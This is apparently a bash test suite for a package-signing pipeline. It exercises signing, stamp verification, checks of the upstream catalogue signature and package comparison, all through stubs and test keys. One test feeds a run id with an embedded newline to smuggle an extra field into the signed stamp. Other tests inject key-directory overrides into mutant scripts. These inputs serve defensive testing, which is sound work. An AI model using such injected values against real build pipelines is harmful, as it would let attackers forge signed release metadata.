for feed in hello "" "$(printf 'A%.0s' {1..64})" "$(printf 'a%.0s' {1..63})" "$(printf 'a%.0s' {1..65})" \
	"$(printf 'a%.0s' {1..64}) " "$(printf 'g%.0s' {1..64})"; do
	signdir os-alpha-1.1.pkg
	rm -f "$T/reply"
	expect_fail "sign: the signing command refuses [$feed]" sg "STUB_PKG_FEED=$feed" "STUB_PKG_REPLY=$T/reply"
	expect_eq "sign: no signature for [$feed]" "$([[ -f $T/reply && ! -s $T/reply ]] && echo empty)" "empty"
done
signdir os-alpha-1.1.pkg
rm -f "$T/reply"
sg "STUB_PKG_FEED=$(printf '0123456789abcdef%.0s' 1 2 3 4)" "STUB_PKG_REPLY=$T/reply" >/dev/null 2>&1
expect_eq "sign: the signing command signs a digest" "$(head -n 1 "$T/reply" 2>/dev/null)" "SIGNATURE"
# a signing reply pkg cannot read (it stops before END): pkg fails, so the signing fails, the key is
# removed and nothing is published
signdir os-alpha-1.1.pkg
if err=$(sg STUB_PKG_TRUNCATE=1 2>&1 >/dev/null); then bad "sign: a malformed signing reply: expected failure"; else ok; fi
expect_eq "sign: pkg refused the malformed signing reply" "$(grep -c 'stub pkg: malformed signing reply' <<<"$err")" 1
expect_eq "sign: nothing published after a malformed reply, and the key removed" \
	"$(exists "$W/site/legotypes-pkg-signing.pub") $(exists "$W/$R/stamp") [$(ls -A "$W/.signing")]" "no no []"
# a cancelled job: TERM reaches the shell while pkg runs, then pkg; the key is removed all the same.
# The stand-in pkg sleeps in place (its pid in $T/blocked) until it is killed: the test waits at most
# 10 s for it, says so if it never came, and leaves nothing running
signdir os-alpha-1.1.pkg
rm -f "$T/blocked"
(cd "$W" && exec env STUB_PATH="$PATH" PATH="$root/tests/stub-vm:$PATH" "GITHUB_RUN_ID=$run_id" \
	"STUB_PKG_BLOCK=$T/blocked" sh scripts/sign-catalogue.sh) >/dev/null 2>&1 &
scpid=$!
started=no
for _ in $(seq 100); do
	if [[ -s $T/blocked ]]; then
		started=yes
		break
	fi
	sleep 0.1
done
expect_eq "sign: the cancelled run reached pkg within 10 s" "$started" yes
kill -TERM "$scpid" 2>/dev/null
sleep 0.3
blocked=$(cat "$T/blocked" 2>/dev/null)
[[ -z $blocked ]] || kill -TERM "$blocked" 2>/dev/null
wait "$scpid" && cancelled=completed || cancelled=failed
expect_eq "sign: a cancelled run fails" "$cancelled" "failed"
expect_eq "sign: key removed after a cancellation" "$(ls -A "$W/.signing")" ""
lingering=no
if [[ -n $blocked ]]; then
	for _ in $(seq 50); do
		kill -0 "$blocked" 2>/dev/null || break
		sleep 0.1
	done
	if kill -0 "$blocked" 2>/dev/null; then
		lingering=yes
		kill -KILL "$blocked" 2>/dev/null
	fi
fi
expect_eq "sign: nothing of the cancelled run is left running" "$lingering" no
signdir os-alpha-1.1.pkg os-beta-9.0.pkg
expect_fail "sign: a release-only package in the catalogue" sg
expect_eq "sign: key removed after a failure" "$(names "$W/.signing")" "* "
signdir
expect_fail "sign: a catalogue package missing" sg
signdir os-alpha-1.1.pkg os-alpha-1.0.pkg
expect_fail "sign: two versions of one package" sg
signdir os-alpha-1.1.pkg
rm "$W/.signing/key"
expect_fail "sign: no key" sg
signdir os-alpha-1.1.pkg
echo >"$W/.signing/key"
expect_fail "sign: an empty key (the secret did not arrive)" sg
expect_eq "sign: nothing published after a failed signing" \
	"$(exists "$W/site/legotypes-pkg-signing.pub") $(exists "$W/$R/stamp")" "no no"
signdir os-alpha-1.1.pkg
cp "$T/other.pem" "$W/.signing/key"
expect_fail "sign: a key the published public key does not match" sg
expect_eq "sign: key removed after a mismatch" "$(names "$W/.signing")" "* "
expect_eq "sign: no stamp after a mismatch" "$(exists "$W/$R/stamp")" "no"
signdir os-alpha-1.1.pkg
trust "$T/other.pub"
expect_fail "sign: a key os-legotypes does not trust (a half-done rotation)" sg
expect_eq "sign: nothing published for an untrusted key" \
	"$(exists "$W/site/legotypes-pkg-signing.pub") $(exists "$W/$R/meta.conf") $(exists "$W/$R/stamp")" "no no no"
# the run id: required and a number, checked before anything is signed
signdir os-alpha-1.1.pkg
expect_fail "sign: GITHUB_RUN_ID unset" norun vm sign-catalogue.sh
expect_eq "sign: nothing signed without a run id" "$(exists "$W/$R/meta.conf") $(exists "$W/$R/stamp")" "no no"
expect_eq "sign: key removed without a run id" "$(names "$W/.signing")" "* "
signdir os-alpha-1.1.pkg
expect_fail "sign: GITHUB_RUN_ID empty" vmenv GITHUB_RUN_ID= -- sign-catalogue.sh
expect_eq "sign: nothing signed with an empty run id" "$(exists "$W/$R/meta.conf")" "no"
signdir os-alpha-1.1.pkg
expect_fail "sign: a run id that is not a number cannot add a line to the stamp" \
	vmenv $'GITHUB_RUN_ID=1\ntree: FreeBSD:15:amd64/26.1' -- sign-catalogue.sh
expect_eq "sign: nothing signed with a malformed run id" "$(exists "$W/$R/meta.conf")" "no"
# PKG=: the pkg the sign job built (pkg-tool.sh); the stub on PATH refuses to run while STUB_PKG_REFUSE is set
mkdir -p "$T/pkgtool/sbin"
# shellcheck disable=SC2016 # $1 and $@ belong to the wrapper
printf '#!/bin/sh\necho "$1" >>"%s"\nSTUB_PKG_REFUSE= exec "%s" "$@"\n' "$T/pkgtool/calls" "$root/tests/stub-vm/pkg" \
	>"$T/pkgtool/sbin/pkg"
chmod +x "$T/pkgtool/sbin/pkg"
signdir os-alpha-1.1.pkg
rm -f "$T/pkgtool/calls"
expect_fail "sign: the stub pkg on PATH refuses while STUB_PKG_REFUSE is set" sg STUB_PKG_REFUSE=1
signdir os-alpha-1.1.pkg
rm -f "$T/pkgtool/calls"
sg "PKG=$T/pkgtool/sbin/pkg" STUB_PKG_REFUSE=1 >/dev/null
expect_eq "sign: PKG= is the pkg that signs and lists the catalogue" "$(sort -u "$T/pkgtool/calls" | tr '\n' ' ')" "info repo "
expect_eq "sign: signed with PKG=" "$(stamped "$W/$R/stamp" "$T/pub.pem") $(cat "$W/$R/meta.conf")" "yes version = 2;"
signdir os-alpha-1.1.pkg
expect_fail "sign: a PKG= that is not there" sg "PKG=$T/pkgtool/sbin/none"
cp "$T/pkgtool/sbin/pkg" "$T/pkgtool/sbin/pkg.noexec"
chmod 644 "$T/pkgtool/sbin/pkg.noexec"
expect_fail "sign: a PKG= that is not executable" sg "PKG=$T/pkgtool/sbin/pkg.noexec"
expect_eq "sign: nothing signed without a pkg" "$(exists "$W/$R/meta.conf") $(names "$W/.signing")" "no * "
signdir os-alpha-1.1.pkg
printf 'ABI=FreeBSD:15:amd64\nSERIES=26.7\nSERVE=FreeBSD:15:amd64/26.1 FreeBSD:15:amd64/26.7\n' >"$W/repo.conf"
mkdir -p "$W/site/FreeBSD:15:amd64/26.1/latest/All"
echo "old" >"$W/site/FreeBSD:15:amd64/26.1/latest/All/os-alpha-1.0.pkg"
sg >/dev/null
expect_eq "sign: a frozen tree is signed too" "$(cat "$W/site/FreeBSD:15:amd64/26.1/latest/meta.conf" 2>/dev/null)" "version = 2;"
expect_eq "sign: a frozen tree may lack a package" "$(grep -c '^Name' "$W/site/FreeBSD:15:amd64/26.1/latest/packages.txt" 2>/dev/null)" "1"
expect_eq "sign: a frozen tree has its own stamp" "$(fields "$W/site/FreeBSD:15:amd64/26.1/latest/stamp" 2>/dev/null)" \
	$'published: <UTC>\nrun: 4815162342\ntree: FreeBSD:15:amd64/26.1'
expect_eq "sign: the frozen tree's stamp verifies" "$(stamped "$W/site/FreeBSD:15:amd64/26.1/latest/stamp" "$T/pub.pem")" "yes"
expect_eq "sign: the frozen tree's stamp is one file too" \
	"$(exists "$W/site/FreeBSD:15:amd64/26.1/latest/stamp.sig") $(exists "$W/site/FreeBSD:15:amd64/26.1/latest/stamp.pub")" "no no"
expect_eq "sign: one publication time for every tree" "$(sed -n 1p "$W/$R/stamp")" \
	"$(sed -n 1p "$W/site/FreeBSD:15:amd64/26.1/latest/stamp" 2>/dev/null)"
expect_eq "sign: no archive of either tree holds a private key" "$(keyscan)" "4 0"
expect_eq "sign: no file of either tree holds a private key" "$(grep -rl 'PRIVATE KEY' "$W/site" "$W/out")" ""
signdir
printf 'ABI=FreeBSD:15:amd64\nSERIES=26.7\nSERVE=FreeBSD:15:amd64/26.1 FreeBSD:15:amd64/26.7\n' >"$W/repo.conf"
mkdir -p "$W/site/FreeBSD:15:amd64/26.1/latest/All"
echo "old" >"$W/site/FreeBSD:15:amd64/26.1/latest/All/os-alpha-1.0.pkg"
expect_eq "sign: the first publish into a new series signs a target tree holding only the built package" \
	"$(sg >/dev/null 2>&1; echo "rc=$?")" "rc=0"
signdir
expect_fail "sign: with one series served, every catalogue package is still required" sg
signdir os-alpha-1.1.pkg
printf 'ABI=FreeBSD:15:amd64\nSERIES=26.7\nSERVE=FreeBSD:15:amd64/26.1 FreeBSD:15:amd64/26.7\n' >"$W/repo.conf"
mkdir -p "$W/site/FreeBSD:15:amd64/26.1/latest/All"
echo "old" >"$W/site/FreeBSD:15:amd64/26.1/latest/All/os-alpha-1.0.pkg"
sg >/dev/null
expect_eq "sign: the root keeps the target tree" "$(grep '^Name' "$W/site/packages.txt" | tr '\n' ' ')" \
	"Name : os-alpha-1.1 Name : os-legotypes-1.0_2 "

# --- stamp-check.sh: the stamp's format, its key and its signature, as sign-catalogue.sh and
# verify-catalogue.sh check it ----------------------------------------------------------------
stc() { sh "$S/stamp-check.sh" "$@"; }
# stbody <file> <line>...: a stamp body of those lines (each LF-terminated), the test key after them
stbody() {
	local f=$1
	shift
	{ printf '%s\n' "$@"; cat "$T/pub.pem"; } >"$f"
}
# stfail <name> <stamp>: stamp-check.sh refuses <stamp> as not a stamp (the format), whatever its signature
stfail() {
	local err
	if err=$(stc "$2" "$T/pub.pem" FreeBSD:15:amd64/26.7 2>&1 >/dev/null); then
		bad "$1: expected failure"
	else
		expect_eq "$1" "$(grep -c 'is not a stamp' <<<"$err")" 1
	fi
}
sb=(published:\ 2026-10-21T12:00:00Z 'run: 4815162342' 'tree: FreeBSD:15:amd64/26.7')
mkstamp "$T/st" FreeBSD:15:amd64/26.7
expect_eq "stamp-check: a stamp as sign-catalogue.sh writes it" "$(stc "$T/st" "$T/pub.pem" FreeBSD:15:amd64/26.7; echo "rc=$?")" \
	$'published 2026-10-21T12:00:00Z\nrc=0'
expect_fail "stamp-check: another tree" stc "$T/st" "$T/pub.pem" FreeBSD:15:amd64/26.1
expect_fail "stamp-check: another key than the one given" stc "$T/st" "$T/other.pub" FreeBSD:15:amd64/26.7
expect_fail "stamp-check: usage" stc "$T/st" "$T/pub.pem"
mkstamp "$T/st2" FreeBSD:15:amd64/26.7 "$T/other.pem"
expect_eq "stamp-check: a signature by another key" \
	"$(stc "$T/st2" "$T/pub.pem" FreeBSD:15:amd64/26.7 2>&1 >/dev/null | grep -c 'signature does not verify')" 1
mkstamp "$T/st2" FreeBSD:15:amd64/26.7 "$T/other.pem" "$T/other.pub"
expect_eq "stamp-check: signed and keyed by another key" \
	"$(stc "$T/st2" "$T/pub.pem" FreeBSD:15:amd64/26.7 2>&1 >/dev/null | grep -c 'carries a key other than')" 1
sed 's/^run: .*/run: 4815162343/' "$T/st" >"$T/st2"
expect_eq "stamp-check: a body edited after signing" \
	"$(stc "$T/st2" "$T/pub.pem" FreeBSD:15:amd64/26.7 2>&1 >/dev/null | grep -c 'signature does not verify')" 1
# the format: every field once, in order, one key block, the signature line last, LF and printable ASCII only
stbody "$T/sb" "${sb[0]}" "${sb[2]}" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: a field missing" "$T/st2"
stbody "$T/sb" "${sb[@]}" "${sb[2]}" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: a field twice" "$T/st2"
stbody "$T/sb" "${sb[1]}" "${sb[0]}" "${sb[2]}" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: the fields out of order" "$T/st2"
stbody "$T/sb" 'published: 2026-10-21 12:00:00' "${sb[1]}" "${sb[2]}" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: a time that is not UTC ISO-8601" "$T/st2"
# a real date and time of day, as lib.php's round trip demands: the same list for both sides
# (vendor/legotypes/tests/stamp-dates.txt, which tests/test_lib.php reads too)
judged=''
while read -r want when; do
	[[ $want == valid || $want == invalid ]] || continue
	stbody "$T/sb" "published: $when" "${sb[1]}" "${sb[2]}" && signbody "$T/sb" "$T/st2"
	if stc "$T/st2" "$T/pub.pem" FreeBSD:15:amd64/26.7 >/dev/null 2>"$T/st.err"; then got=valid
	elif grep -q 'is not a stamp' "$T/st.err"; then got=invalid
	else got=error; fi
	[[ $got == "$want" ]] || judged+="$when:$got "
done <"$root/vendor/legotypes/tests/stamp-dates.txt"
expect_eq "stamp-check: every date in stamp-dates.txt judged as lib.php judges it" "$judged" ""
expect_eq "stamp-check: stamp-dates.txt holds both kinds" \
	"$(grep -c '^valid ' "$root/vendor/legotypes/tests/stamp-dates.txt") $(grep -c '^invalid ' "$root/vendor/legotypes/tests/stamp-dates.txt")" "7 15"
stbody "$T/sb" "${sb[0]}" 'run: 48x5' "${sb[2]}" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: a run that is not digits" "$T/st2"
stbody "$T/sb" "${sb[0]}" "${sb[1]}" 'tree: ' && signbody "$T/sb" "$T/st2"
stfail "stamp-check: an empty tree" "$T/st2"
stbody "$T/sb" "${sb[@]}" && cat "$T/pub.pem" >>"$T/sb" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: two key blocks" "$T/st2"
printf '%s\n' "${sb[@]}" >"$T/sb" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: no key block" "$T/st2"
{ printf '%s\n' "${sb[@]}" '-----BEGIN PUBLIC KEY-----' '-----END PUBLIC KEY-----'; } >"$T/sb" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: an empty key block" "$T/st2"
{ printf '%s\n' "${sb[@]}"; awk 'NR == 2 { printf "%s", $0; next } { print }' "$T/pub.pem"; } >"$T/sb" && signbody "$T/sb" "$T/st2"
stfail "stamp-check: a key line over 64 characters" "$T/st2"
{ cat "$T/st"; echo 'note: hello'; } >"$T/st2"
stfail "stamp-check: a line after the signature" "$T/st2"
{ cat "$T/st"; sed -n '$p' "$T/st"; } >"$T/st2"
stfail "stamp-check: a second signature line" "$T/st2"
head -c "$(($(wc -c <"$T/st") - 1))" "$T/st" >"$T/st2"
stfail "stamp-check: no final newline" "$T/st2"
stbody "$T/sb" "${sb[@]}" && perl -pe 's/\n/\r\n/' "$T/sb" >"$T/sb.crlf" && signbody "$T/sb.crlf" "$T/st2"
expect_eq "stamp-check: CR line ends, refused byte by byte" \
	"$(stc "$T/st2" "$T/pub.pem" FreeBSD:15:amd64/26.7 2>&1 >/dev/null | grep -c 'is not a stamp: a byte other than printable ASCII and LF')" 1
stbody "$T/sb" "${sb[0]}" "${sb[1]}" $'tree: FreeBSD:15:amd64/26.7\303\251' && signbody "$T/sb" "$T/st2"
expect_eq "stamp-check: a byte beyond ASCII, refused byte by byte" \
	"$(stc "$T/st2" "$T/pub.pem" FreeBSD:15:amd64/26.7 2>&1 >/dev/null | grep -c 'is not a stamp: a byte other than printable ASCII and LF')" 1
stbody "$T/sb" "${sb[0]}" $'run:\t4815162342' "${sb[2]}" && signbody "$T/sb" "$T/st2"
expect_eq "stamp-check: a tab, refused byte by byte" \
	"$(stc "$T/st2" "$T/pub.pem" FreeBSD:15:amd64/26.7 2>&1 >/dev/null | grep -c 'is not a stamp: a byte other than printable ASCII and LF')" 1
{ sed '$d' "$T/st"; echo 'signature: not*base64'; } >"$T/st2"
stfail "stamp-check: a signature that is not base64" "$T/st2"
{ sed '$d' "$T/st"; echo 'signature: '; } >"$T/st2"
stfail "stamp-check: an empty signature" "$T/st2"
: >"$T/st2"
stfail "stamp-check: an empty file" "$T/st2"
{ cat "$T/st"; head -c 66000 /dev/zero | tr '\0' 'A'; echo; } >"$T/st2"
expect_eq "stamp-check: a file over 64 KiB" \
	"$(stc "$T/st2" "$T/pub.pem" FreeBSD:15:amd64/26.7 2>&1 >/dev/null | grep -c 'over 65536 bytes')" 1

# --- upstream.sh (stub curl serves a fake mirror) -----------------------------
# mirror <series...>: a fake OPNsense mirror with those series under FreeBSD:15:amd64; the root
# index links ABI directories as Apache does for names with a colon ("./FreeBSD:15:amd64/")
mirror() {
	export STUB_MIRROR="$T/mirror" STUB_MIRROR_URL=https://mirror.test UPSTREAM_MIRROR=https://mirror.test
	rm -rf "$STUB_MIRROR"
	mkdir -p "$STUB_MIRROR/FreeBSD:15:amd64"
	printf '<a href="./FreeBSD:14:amd64/">FreeBSD:14:amd64/</a>\n<a href="./FreeBSD:15:amd64/">FreeBSD:15:amd64/</a>\n<a href="sets/">sets/</a>\n' \
		>"$STUB_MIRROR/index.html"
	local s
	printf '<a href="snapshots/">snapshots/</a>\n' >"$STUB_MIRROR/FreeBSD:15:amd64/index.html"
	for s in "$@"; do
		printf '<a href="%s/">%s/</a>\n' "$s" "$s" >>"$STUB_MIRROR/FreeBSD:15:amd64/index.html"
		mkdir -p "$STUB_MIRROR/FreeBSD:15:amd64/$s/latest"
	done
}
# site <series> <json line...>: that series' catalogue (packagesite.pkg holding packagesite.yaml,
# and its .sig and .pub made as pkg makes them: the signature over the file's sha256 hex, by the test key)
site() {
	local s=$1 d
	shift
	d=$(mktemp -d)
	printf '%s\n' "$@" >"$d/packagesite.yaml"
	openssl dgst -sha256 -r "$d/packagesite.yaml" | cut -d' ' -f1 | tr -d '\n' |
		openssl dgst -sha256 -sign "$T/key.pem" -out "$d/packagesite.yaml.sig"
	cp "$T/pub.pem" "$d/packagesite.yaml.pub"
	tar -cf "$STUB_MIRROR/FreeBSD:15:amd64/$s/latest/packagesite.pkg" -C "$d" packagesite.yaml.sig packagesite.yaml.pub packagesite.yaml
	rm -rf "$d"
}
core() { # core <version> <FreeBSD_version> <dependency names...>
	local v=$1 f=$2
	shift 2
	jq -cn --arg v "$v" --arg f "$f" --args '{name: "opnsense", version: $v,
		annotations: {FreeBSD_version: $f}, deps: ($ARGS.positional | map({key: ., value: {}}) | from_entries)}' "$@"
}
# the harness runs a copy of upstream.sh with its fingerprint directory (the one line that
# names it) substituted: the production script honours no environment override of it
mkdir -p "$T/upcopy/scripts" "$T/upfp"
cp "$S/repo.sh" "$T/upcopy/scripts/"
sed "s|^keys=.*|keys=$T/upfp|" "$root/scripts/upstream.sh" >"$T/upcopy/scripts/upstream.sh"
printf 'function: "sha256"\nfingerprint: "%s"\n' "$(openssl dgst -sha256 -r "$T/pub.pem" | cut -d' ' -f1)" >"$T/upfp/test"
up() { bash "$T/upcopy/scripts/upstream.sh" "$@"; }
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
mirror 26.1 26.7
site 26.7 "$(core 26.7.5 1501000 php85-curl php85-xml py313-requests pkg)" '{"name":"php85","version":"8.5.10"}'
expect_eq "upstream facts" "$(up)" $'NEWEST=26.7\nNEXT_ABI=\nSERIES=26.7\nCORE=26.7.5\nPHP=85\nPYTHON=313\nFREEBSD=15.1'
mirror 26.7 27.1
site 26.7 "$(core 26.7.9 1501000 php85-curl py313-requests)"
site 27.1 "$(core 27.1 1502000 php86-curl py314-requests)"
expect_eq "newest series beside the target's facts" "$(up | grep -E '^(NEWEST|SERIES|PHP)=')" $'NEWEST=27.1\nSERIES=26.7\nPHP=85'
expect_eq "facts for a named series" "$(up 27.1 | grep -E '^(SERIES|PHP|PYTHON|FREEBSD)=')" $'SERIES=27.1\nPHP=86\nPYTHON=314\nFREEBSD=15.2'
printf '<a href="./FreeBSD:16:amd64/">FreeBSD:16:amd64/</a>\n' >>"$STUB_MIRROR/index.html"
mkdir -p "$STUB_MIRROR/FreeBSD:16:amd64"
printf '<a href="snapshots/">snapshots/</a>\n' >"$STUB_MIRROR/FreeBSD:16:amd64/index.html"
expect_eq "a next FreeBSD major with only snapshots is not reported yet" "$(up | grep '^NEXT_ABI=')" "NEXT_ABI="
printf '<a href="27.7/">27.7/</a>\n' >>"$STUB_MIRROR/FreeBSD:16:amd64/index.html"
expect_eq "next FreeBSD major" "$(up | grep '^NEXT_ABI=')" "NEXT_ABI=FreeBSD:16:amd64"
mirror 26.7
expect_fail "target series without a catalogue" up
site 26.7 "$(core 26.7.5 1501000 php84-curl php85-xml py313-requests)"
expect_fail "core naming two PHP versions" up
site 26.7 '{"name":"php85","version":"8.5.10"}'
expect_fail "no core package" up
site 26.7 "$(core 26.7.5 1501000 php85-curl)"
expect_fail "core naming no Python" up
mirror 26.7
printf '<a href="sets/">sets/</a>\n' >"$STUB_MIRROR/index.html"
expect_fail "mirror without our ABI" up
rm -rf "$STUB_MIRROR"
expect_fail "mirror unreachable" up

# the catalogue's signature: signed by the test key (above) passes; everything else fails closed
mirror 26.7
site 26.7 "$(core 26.7.5 1501000 php85-curl py313-requests)"
expect_eq "upstream: a catalogue signed by a trusted key" "$(up | grep '^CORE=')" "CORE=26.7.5"
pk_dir="$T/upsite"
repack() { # repack <member to leave out>: the catalogue again without that member
	rm -rf "$pk_dir"
	mkdir -p "$pk_dir"
	tar -xf "$STUB_MIRROR/FreeBSD:15:amd64/26.7/latest/packagesite.pkg" -C "$pk_dir"
	[[ -z ${1:-} ]] || rm "$pk_dir/$1"
	(cd "$pk_dir" && tar -cf "$STUB_MIRROR/FreeBSD:15:amd64/26.7/latest/packagesite.pkg" packagesite.yaml*)
}
repack packagesite.yaml.sig
expect_fail "upstream: no signature" up
site 26.7 "$(core 26.7.5 1501000 php85-curl py313-requests)"
repack packagesite.yaml.pub
expect_fail "upstream: no key" up
site 26.7 "$(core 26.7.5 1501000 php85-curl py313-requests)"
repack
sed -i.bak 's/26\.7\.5/26.7.6/' "$pk_dir/packagesite.yaml"
(cd "$pk_dir" && tar -cf "$STUB_MIRROR/FreeBSD:15:amd64/26.7/latest/packagesite.pkg" packagesite.yaml.sig packagesite.yaml.pub packagesite.yaml)
expect_fail "upstream: tampered catalogue" up
site 26.7 "$(core 26.7.5 1501000 php85-curl py313-requests)"
repack
openssl rsa -in "$T/other.pem" -pubout -out "$pk_dir/packagesite.yaml.pub" 2>/dev/null
openssl dgst -sha256 -r "$pk_dir/packagesite.yaml" | cut -d' ' -f1 | tr -d '\n' |
	openssl dgst -sha256 -sign "$T/other.pem" -out "$pk_dir/packagesite.yaml.sig"
(cd "$pk_dir" && tar -cf "$STUB_MIRROR/FreeBSD:15:amd64/26.7/latest/packagesite.pkg" packagesite.yaml.sig packagesite.yaml.pub packagesite.yaml)
expect_fail "upstream: signed by a key that is no trusted fingerprint" up
site 26.7 "$(core 26.7.5 1501000 php85-curl py313-requests)"
repack
openssl dgst -sha256 -r "$pk_dir/packagesite.yaml" | cut -d' ' -f1 | tr -d '\n' |
	openssl dgst -sha256 -sign "$T/other.pem" -out "$pk_dir/packagesite.yaml.sig"
(cd "$pk_dir" && tar -cf "$STUB_MIRROR/FreeBSD:15:amd64/26.7/latest/packagesite.pkg" packagesite.yaml.sig packagesite.yaml.pub packagesite.yaml)
expect_fail "upstream: a trusted key with another key's signature" up
site 26.7 "$(core 26.7.5 1501000 php85-curl py313-requests)"
rm "$T/upfp/test"
expect_fail "upstream: no fingerprint file" up
: >"$T/upfp/test"
expect_fail "upstream: an empty fingerprint file" up
rm -rf "$T/upfp"
expect_fail "upstream: no fingerprint directory" up
# every keys= in the script (any indentation, any condition) must be the one literal line
keyline() { echo "$(grep -o 'keys=' "$1" | wc -l | tr -d ' ') $(grep -c '^keys="\$here/../keys/upstream"$' "$1")"; }
expect_eq "upstream: the production script's key directory is one literal line, no override" "$(keyline "$root/scripts/upstream.sh")" "1 1"
{ cat "$root/scripts/upstream.sh"; echo '[[ -n ${X:-} ]] && keys=$X'; } >"$T/mutant.sh"
expect_eq "upstream: the static check rejects an override" "$(keyline "$T/mutant.sh")" "2 1"
sed 's|^keys=.*|[[ -n ${X:-} ]] \&\& keys=$X; keys="$here/../keys/upstream"|' "$root/scripts/upstream.sh" >"$T/mutant.sh"
expect_eq "upstream: the static check rejects a conditional on the literal line" "$(keyline "$T/mutant.sh")" "2 0"
# a match in the first of two fingerprint files, the second large: no SIGPIPE-driven failure
mkdir -p "$T/upfp"
printf 'function: "sha256"\nfingerprint: "%s"\n' "$(openssl dgst -sha256 -r "$T/pub.pem" | cut -d' ' -f1)" >"$T/upfp/a"
head -c 3000000 /dev/zero | tr '\0' 'x' >"$T/upfp/b"
site 26.7 "$(core 26.7.5 1501000 php85-curl py313-requests)"
expect_eq "upstream: a match in the first of two fingerprint files" "$(up | grep '^CORE=')" "CORE=26.7.5"
expect_eq "upstream: the vendored OPNsense fingerprint" "$(cat "$root"/keys/upstream/pkg.opnsense.org.20260608)" \
	$'function: "sha256"\nfingerprint: "9f3b76ffef38fb6405595038b324b61043c9a2c375ae5c151d628508e9a845ce"'
unset STUB_MIRROR STUB_MIRROR_URL UPSTREAM_MIRROR

# --- compare-package.sh -------------------------------------------------------
mkpkg() { # mkpkg <file> <+MANIFEST json> [<path> <content>]...: a package with its manifest and those files
	local d out=$1 m=$2
	shift 2
	d=$(mktemp -d)
	printf '%s' "$m" >"$d/+MANIFEST"
	local names=(+MANIFEST)
	while [[ $# -ge 2 ]]; do
		mkdir -p "$d/$(dirname "${1#/}")"
		printf '%s' "$2" >"$d/${1#/}"
		names+=("${1#/}")
		shift 2
	done
	tar -cf "$out" -C "$d" "${names[@]}"
	rm -rf "$d"
}
base='{"name":"os-alpha","abi":"FreeBSD:15:amd64","arch":"freebsd:15:x86:64","flatsize":10,
 "annotations":{"product_abi":"26.7","FreeBSD_version":"1500068","product_hash":"aaaaaaa"},
 "scripts":{"post-install":"echo hi"},
 "files":{"/usr/local/a":{"sum":"1$x","perm":"0644","mtime":1},"/usr/local/b":{"sum":"1$y","perm":"0755","mtime":1}}}'
mod() { jq -c "$@" <<<"$base"; }
cmpk() { bash "$root/scripts/compare-package.sh" "$T/a.pkg" "$T/b.pkg"; echo "rc=$?"; }
mkpkg "$T/a.pkg" "$base"
mkpkg "$T/b.pkg" "$(mod '.annotations.product_hash = "bbbbbbb" | .annotations.FreeBSD_version = "1501000" | .flatsize = 99 | .files["/usr/local/a"].mtime = 9')"
expect_eq "compare: commit, FreeBSD minor, flatsize and mtimes are not material" "$(cmpk)" "rc=0"
mkpkg "$T/b.pkg" "$(mod '.annotations.product_abi = "27.1"')"
expect_eq "compare: series" "$(cmpk)" $'product_abi: "26.7" -> "27.1"\nrc=1'
mkpkg "$T/b.pkg" "$(mod '.annotations.FreeBSD_version = "1600010" | .abi = "FreeBSD:16:amd64"')"
expect_eq "compare: FreeBSD major and ABI" "$(cmpk)" $'abi: "FreeBSD:15:amd64" -> "FreeBSD:16:amd64"\nfreebsd_major: 15 -> 16\nrc=1'
mkpkg "$T/b.pkg" "$(mod '.deps = {"php86":{"origin":"lang/php86","version":"8.6.0"}}')"
expect_eq "compare: a dependency appears" "$(cmpk)" $'deps: [] -> ["php86"]\nrc=1'
mkpkg "$T/b.pkg" "$(mod '.scripts["post-install"] = "echo bye" | .scripts["pre-deinstall"] = "x"')"
expect_eq "compare: scripts" "$(cmpk)" $'script post-install: changed\nscript pre-deinstall: added\nrc=1'
mkpkg "$T/b.pkg" "$(mod '.files["/usr/local/a"].perm = "0755" | .files["/usr/local/b"].sum = "1$z" | .files["/usr/local/c"] = {"sum":"1$c","perm":"0644"}')"
expect_eq "compare: files" "$(cmpk)" $'file /usr/local/a: mode 0644 -> 0755\nfile /usr/local/b: content changed\nfile /usr/local/c: added\nrc=1'
vf='/usr/local/opnsense/version/alpha'
vj() { printf '{"product_hash": "%s", "product_version": "%s"}' "$1" "$2"; }
mkpkg "$T/a.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v1","perm":"0644"}')" "$vf" "$(vj aaaaaaa 1.0)"
mkpkg "$T/b.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v2","perm":"0644"}')" "$vf" "$(vj bbbbbbb 1.0)"
expect_eq "compare: a version file differing only in its commit hash is not material" "$(cmpk)" "rc=0"
mkpkg "$T/b.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v3","perm":"0644"}')" "$vf" "$(vj bbbbbbb 1.1)"
expect_eq "compare: a version file differing otherwise is" "$(cmpk)" $'file /usr/local/opnsense/version/alpha: content changed\nrc=1'
vjt() { printf '{"product_hash": "%s", "product_tree": "%s", "product_version": "%s"}' "$1" "$2" "$3"; }
mkpkg "$T/a.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v4","perm":"0644"}')" "$vf" "$(vjt aaaaaaa 1111 1.0)"
mkpkg "$T/b.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v5","perm":"0644"}')" "$vf" "$(vjt bbbbbbb 2222 1.0)"
expect_eq "compare: a version file differing only in its commit hash and product_tree's value is not material" "$(cmpk)" "rc=0"
mkpkg "$T/a.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v1","perm":"0644"}')" "$vf" "$(vj aaaaaaa 1.0)"
expect_eq "compare: product_tree added (a build in a newer framework) is material" "$(cmpk)" $'file /usr/local/opnsense/version/alpha: content changed\nrc=1'
vjf() { printf '{"product_fingerprint": "%s:%s", "product_hash": "%s", "product_tree": "%s", "product_version": "%s"}' "$1" "$2" "$1" "$2" "$3"; }
mkpkg "$T/a.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v6","perm":"0644"}')" "$vf" "$(vjf aaaaaaa 111111111 1.0)"
mkpkg "$T/b.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v7","perm":"0644"}')" "$vf" "$(vjf bbbbbbb 222222222 1.0)"
